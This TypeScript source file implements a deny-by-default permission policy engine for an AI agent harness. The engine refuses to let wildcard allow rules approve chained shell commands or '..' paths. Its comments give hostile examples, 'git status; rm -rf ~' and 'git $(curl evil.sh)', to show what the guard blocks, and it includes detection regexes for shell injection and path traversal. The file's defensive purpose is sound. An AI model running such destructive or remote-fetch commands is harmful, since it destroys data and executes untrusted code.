/**
 * The policy engine — answering without a human (ch. 9 §9.6).
 *
 * Two jobs, kept separate on purpose:
 *
 *   1. **Decide intent.** "Is this an allow or a deny?" — that is this module.
 *   2. **Bind to a native option.** The harness's own option ids
 *      (`allow_once`, a UUID, `acceptEdits`) are the adapter's business, so the
 *      *router* maps a decision onto a concrete `AttentionOption` via
 *      `bindOutcome()` below.
 *
 * Rules are **deny-by-default**: no match + no human + no timeout = deny.
 *
 * Conflict resolution is **most-restrictive-wins**, not first-match-wins: a
 * later blanket `allow` cannot quietly override an earlier `rm -rf *` deny.
 * Order in the file therefore does not matter for safety, which is a property
 * worth having in a file that grants autonomy.
 */

import type { Decision, PolicyIntent } from '../contract/api.ts';
import type {
  AttentionOption,
  AttentionOptionKind,
  AttentionOutcome,
  AttentionRequest,
} from '../contract/attention.ts';
import { AdapterInvalidError } from './errors.ts';

export type PolicyAction =
  | 'allow_once'
  | 'allow_always'
  | 'reject_once'
  | 'reject_always'
  | 'abort'
  | 'defer';

export const POLICY_ACTIONS: readonly PolicyAction[] = [
  'allow_once',
  'allow_always',
  'reject_once',
  'reject_always',
  'abort',
  'defer',
];

/** Higher number = more restrictive. Used to resolve conflicts. */
const RESTRICTIVENESS: Readonly<Record<PolicyAction, number>> = {
  defer: 0,
  allow_always: 1,
  allow_once: 2,
  reject_once: 3,
  reject_always: 4,
  abort: 5,
};

export interface PolicyMatch {
  agent?: string;
  kind?: string;
  tool?: string;
  command?: string;
  path?: string;
  /** Scopes a rule to one session: how "allow for this session" is enforced. */
  sessionId?: string;
}

export interface PolicyRule {
  match: PolicyMatch;
  action: PolicyAction;
  /** Where it came from, for `explain()`. */
  source: string;
  index: number;
}

export interface PolicyEngine {
  add(raw: unknown[], source?: string): number;
  /** Load rules from JSON: an array, or `{ "policy": [...] }`. */
  loadJson(text: string, source: string): number;
  isEmpty(): boolean;
  rules(): readonly PolicyRule[];
  explain(intent: PolicyIntent): Decision;
  /** Drop every rule scoped to one session (its "allow for this session" grants). Returns how many. */
  forgetSession(sessionId: string): number;
}

function escapeRegExp(ch: string): string {
  return ch.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
}

/** `*` = any run of characters, `?` = one. Anchored. */
export function globToRegExp(glob: string): RegExp {
  let out = '^';
  for (const ch of glob) {
    if (ch === '*') out += '.*';
    else if (ch === '?') out += '.';
    else out += escapeRegExp(ch);
  }
  return new RegExp(`${out}$`);
}

const isGlob = (pattern: string): boolean => pattern.includes('*') || pattern.includes('?');

const fieldMatches = (pattern: string | undefined, value: string | undefined): boolean => {
  if (pattern === undefined || pattern === '*' || pattern === '') return true;
  if (value === undefined) return false;
  if (isGlob(pattern)) return globToRegExp(pattern).test(value);
  return pattern === value;
};

/**
 * Shell syntax that can chain, substitute or redirect. A command containing any
 * of these is not "one command", so `git *` must not approve
 * `git status; rm -rf ~` or `git $(curl evil.sh)`.
 */
const SHELL_COMPOUND = /[;&|`$<>\n\r\\]/;

/** A path that walks out of wherever its glob was meant to confine it. */
const PATH_ESCAPE = /(^|[\\/])\.\.([\\/]|$)|\0/;

export const isCompoundCommand = (command: string): boolean => SHELL_COMPOUND.test(command);
export const isEscapingPath = (path: string): boolean => PATH_ESCAPE.test(path);

const PERMISSIVE: ReadonlySet<PolicyAction> = new Set(['allow_once', 'allow_always']);

/**
 * Why a permissive wildcard rule may not grant this intent, or null if it may.
 *
 * Asymmetric on purpose: a DENY glob is allowed to over-match (failing closed is
 * the safe direction), but an ALLOW glob must never stretch over a compound
 * command or an escaping path. Only an exact, literal pattern — the user wrote out
 * that whole string — may approve one.
 */
const wildcardRefusal = (rule: PolicyRule, intent: PolicyIntent): string | null => {
  if (!PERMISSIVE.has(rule.action)) return null;
  const { command, path } = rule.match;
  if (
    intent.command !== undefined &&
    command !== undefined &&
    command !== '' &&
    (command === '*' || isGlob(command)) &&
    isCompoundCommand(intent.command)
  ) {
    return `command contains shell chaining/substitution/redirection; wildcard rule ${rule.index} cannot allow it`;
  }
  if (
    intent.path !== undefined &&
    path !== undefined &&
    path !== '' &&
    (path === '*' || isGlob(path)) &&
    isEscapingPath(intent.path)
  ) {
    return `path contains '..' or NUL; wildcard rule ${rule.index} cannot allow it`;
  }
  return null;
};

const fieldsMatch = (rule: PolicyRule, intent: PolicyIntent): boolean => {
  const { match } = rule;
  return (
    fieldMatches(match.agent, intent.agent) &&
    fieldMatches(match.kind, intent.kind) &&
    fieldMatches(match.tool, intent.tool) &&
    fieldMatches(match.command, intent.command) &&
    fieldMatches(match.path, intent.path) &&
    fieldMatches(match.sessionId, intent.sessionId)
  );
};

const ruleMatches = (rule: PolicyRule, intent: PolicyIntent): boolean =>
  fieldsMatch(rule, intent) && wildcardRefusal(rule, intent) === null;

const isRecord = (v: unknown): v is Record<string, unknown> =>
  typeof v === 'object' && v !== null && !Array.isArray(v);

const describeMatch = (match: PolicyMatch): string =>
  Object.entries(match)
    .map(([k, v]) => `${k}=${v ?? '*'}`)
    .join(' ') || '*';

function coerceRule(raw: unknown, source: string, index: number): PolicyRule {
  if (typeof raw !== 'object' || raw === null || Array.isArray(raw)) {
    throw new AdapterInvalidError(`${source}[${index}]`, 'a rule must be an object');
  }
  const table = raw as Record<string, unknown>;
  const action = String(table.action ?? '');
  if (!POLICY_ACTIONS.includes(action as PolicyAction)) {
    throw new AdapterInvalidError(
      `${source}[${index}].action`,
      `unknown action '${action}' (expected one of ${POLICY_ACTIONS.join(', ')})`,
    );
  }
  const matchRaw = table.match;
  const match: PolicyMatch = {};
  if (matchRaw !== undefined) {
    if (typeof matchRaw !== 'object' || matchRaw === null || Array.isArray(matchRaw)) {
      throw new AdapterInvalidError(`${source}[${index}].match`, 'must be an object');
    }
    for (const [key, value] of Object.entries(matchRaw as Record<string, unknown>)) {
      if (!['agent', 'kind', 'tool', 'command', 'path', 'sessionId'].includes(key)) {
        throw new AdapterInvalidError(
          `${source}[${index}].match.${key}`,
          `unknown match field (expected agent, kind, tool, command, path, sessionId)`,
        );
      }
      match[key as keyof PolicyMatch] = String(value);
    }
  }
  return { match, action: action as PolicyAction, source, index };
}

export function createPolicy(): PolicyEngine {
  const rules: PolicyRule[] = [];

  const engine: PolicyEngine = {
    add(raw, source = 'inline') {
      const start = rules.length;
      for (const [i, entry] of raw.entries()) rules.push(coerceRule(entry, source, start + i));
      return rules.length - start;
    },

    loadJson(text, source) {
      let parsed: unknown;
      try {
        parsed = JSON.parse(text);
      } catch (error) {
        throw new AdapterInvalidError(source, `not valid JSON: ${String(error)}`);
      }

      // Accept either a bare array or `{ "policy": [...] }`, so a file can carry
      // comments-adjacent metadata later without breaking the common shape.
      const entries = Array.isArray(parsed)
        ? parsed
        : isRecord(parsed) && Array.isArray(parsed.policy)
          ? (parsed.policy as unknown[])
          : undefined;
      if (!entries || entries.length === 0) {
        throw new AdapterInvalidError(source, 'expected a JSON array of rules, or { "policy": [...] }');
      }

      const start = rules.length;
      for (const [i, entry] of entries.entries()) rules.push(coerceRule(entry, source, start + i));
      return entries.length;
    },

    isEmpty: () => rules.length === 0,
    rules: () => rules,

    forgetSession(sessionId) {
      let removed = 0;
      for (let i = rules.length - 1; i >= 0; i -= 1) {
        if (rules[i]?.match.sessionId === sessionId) {
          rules.splice(i, 1);
          removed += 1;
        }
      }
      return removed;
    },

    explain(intent) {
      const matched = rules.filter((rule) => ruleMatches(rule, intent));
      if (matched.length === 0) {
        const refused = rules
          .filter((rule) => fieldsMatch(rule, intent))
          .map((rule) => wildcardRefusal(rule, intent))
          .filter((why): why is string => why !== null);
        return {
          action: 'reject_once',
          rule: null,
          reason:
            refused.length > 0
              ? `deny-by-default: ${refused.join('; ')}.`
              : 'no policy rule matched — deny-by-default (ch. 9 §9.6). Nothing is authorised without a human, a rule, or a timeout.',
        };
      }
      const winner = matched.reduce((best, rule) =>
        RESTRICTIVENESS[rule.action] > RESTRICTIVENESS[best.action] ? rule : best,
      );
      return {
        action: winner.action,
        rule: {
          source: 'policy',
          index: winner.index,
          match: describeMatch(winner.match),
        },
        reason:
          matched.length > 1
            ? `${matched.length} rules matched; the most restrictive won (${winner.action}).`
            : `rule ${winner.index} matched (${describeMatch(winner.match)}) -> ${winner.action}.`,
      };
    },
  };

  return engine;
}

const ACTION_TO_OPTION_KIND: Readonly<Record<PolicyAction, AttentionOptionKind>> = {
  allow_once: 'allow_once',
  allow_always: 'allow_always',
  reject_once: 'reject_once',
  reject_always: 'reject_always',
  abort: 'reject_once',
  defer: 'other',
};

/**
 * Turn a decision into a concrete outcome, using the harness's own option ids
 * (ch. 9 §9.2 — the protocol's option vocabulary, preserved verbatim).
 *
 * `abort` never silently proceeds: it cancels the turn, which is the right
 * answer for an exhausted quota.
 */
export function bindOutcome(action: PolicyAction, request?: AttentionRequest): AttentionOutcome {
  if (action === 'defer') return { type: 'deferred' };
  if (action === 'abort') return { type: 'cancelled' };

  const options: AttentionOption[] = request?.options ?? [];
  const preferred = ACTION_TO_OPTION_KIND[action];
  const exact = options.find((option) => option.kind === preferred);
  if (exact) return { type: 'selected', optionId: exact.id };

  if (action.startsWith('allow')) {
    const fallback =
      options.find((o) => o.kind === 'allow_once') ?? options.find((o) => o.kind === 'allow_always');
    if (fallback) return { type: 'selected', optionId: fallback.id };
    return { type: 'approved' };
  }

  const fallback =
    options.find((o) => o.kind === 'reject_once') ?? options.find((o) => o.kind === 'reject_always');
  if (fallback) return { type: 'selected', optionId: fallback.id };
  return { type: 'rejected' };
}

/** Map the caller's `onNoAnswer` onto the same vocabulary. */
export function noAnswerOutcome(
  onNoAnswer: 'deny' | 'cancel' | 'defer' | 'allow_once',
  request?: AttentionRequest,
): AttentionOutcome {
  switch (onNoAnswer) {
    case 'deny':
      return bindOutcome('reject_once', request);
    case 'cancel':
      return { type: 'cancelled' };
    case 'defer':
      return { type: 'deferred' };
    case 'allow_once':
      return bindOutcome('allow_once', request);
  }
}

/** Extract an intent from a request, for matching. */
export function intentFrom(
  request: AttentionRequest,
  extra: { agent?: string; tool?: string; command?: string; path?: string } = {},
): PolicyIntent {
  return {
    sessionId: request.sessionId,
    agent: extra.agent,
    kind: request.kind,
    tool: extra.tool,
    command: extra.command,
    path: extra.path,
  };
}
